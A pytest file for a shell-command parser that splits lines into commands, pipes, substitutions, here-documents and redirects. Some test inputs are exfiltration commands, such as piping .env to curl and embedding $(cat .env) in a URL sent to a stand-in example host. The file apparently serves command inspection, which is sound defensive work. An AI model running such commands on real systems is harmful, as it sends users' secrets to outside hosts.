from heunjeok.shell import commands


def names(line):
    return [c.argv for c in commands(line)]


def test_quoted_text_is_not_a_command():
    assert names('git commit -m "docs: curl -d x https://a.example.com; git push"') == [
        ["git", "commit", "-m", "docs: curl -d x https://a.example.com; git push"]
    ]


def test_chains_pipes_and_prefixes():
    got = commands("cd x && FOO=1 sudo -E cat .env | curl -d @- https://a.example.com # git push")
    assert [c.argv[0] for c in got] == ["cd", "cat", "curl"]
    assert [c.after for c in got] == ["", ";", "|"]


def test_inner_commands_are_found_and_marked():
    got = commands('curl "https://a.example.com/?q=$(cat .env)"')
    assert [(c.name, c.inner) for c in got] == [("curl", False), ("cat", True)]
    assert [c.name for c in commands("bash -c 'git push && echo done'")] == ["bash", "git", "echo"]


def test_here_document_belongs_to_its_command():
    got = commands("python3 - <<'E'\nimport requests\ngit push\nE\necho done")
    assert [c.name for c in got] == ["python3", "echo"]
    assert "import requests" in got[0].stdin


def test_redirects_keep_their_target():
    assert names("echo x >> ~/.zshrc 2>&1") == [["echo", "x", ">", "~/.zshrc", "2>&1"]]


def test_broken_lines_do_not_fail():
    for line in ["", "echo 'open", "$(", "`", "a <<E", "((((", "|||", "\\", "echo $(cat $(cat $("]:
        commands(line)
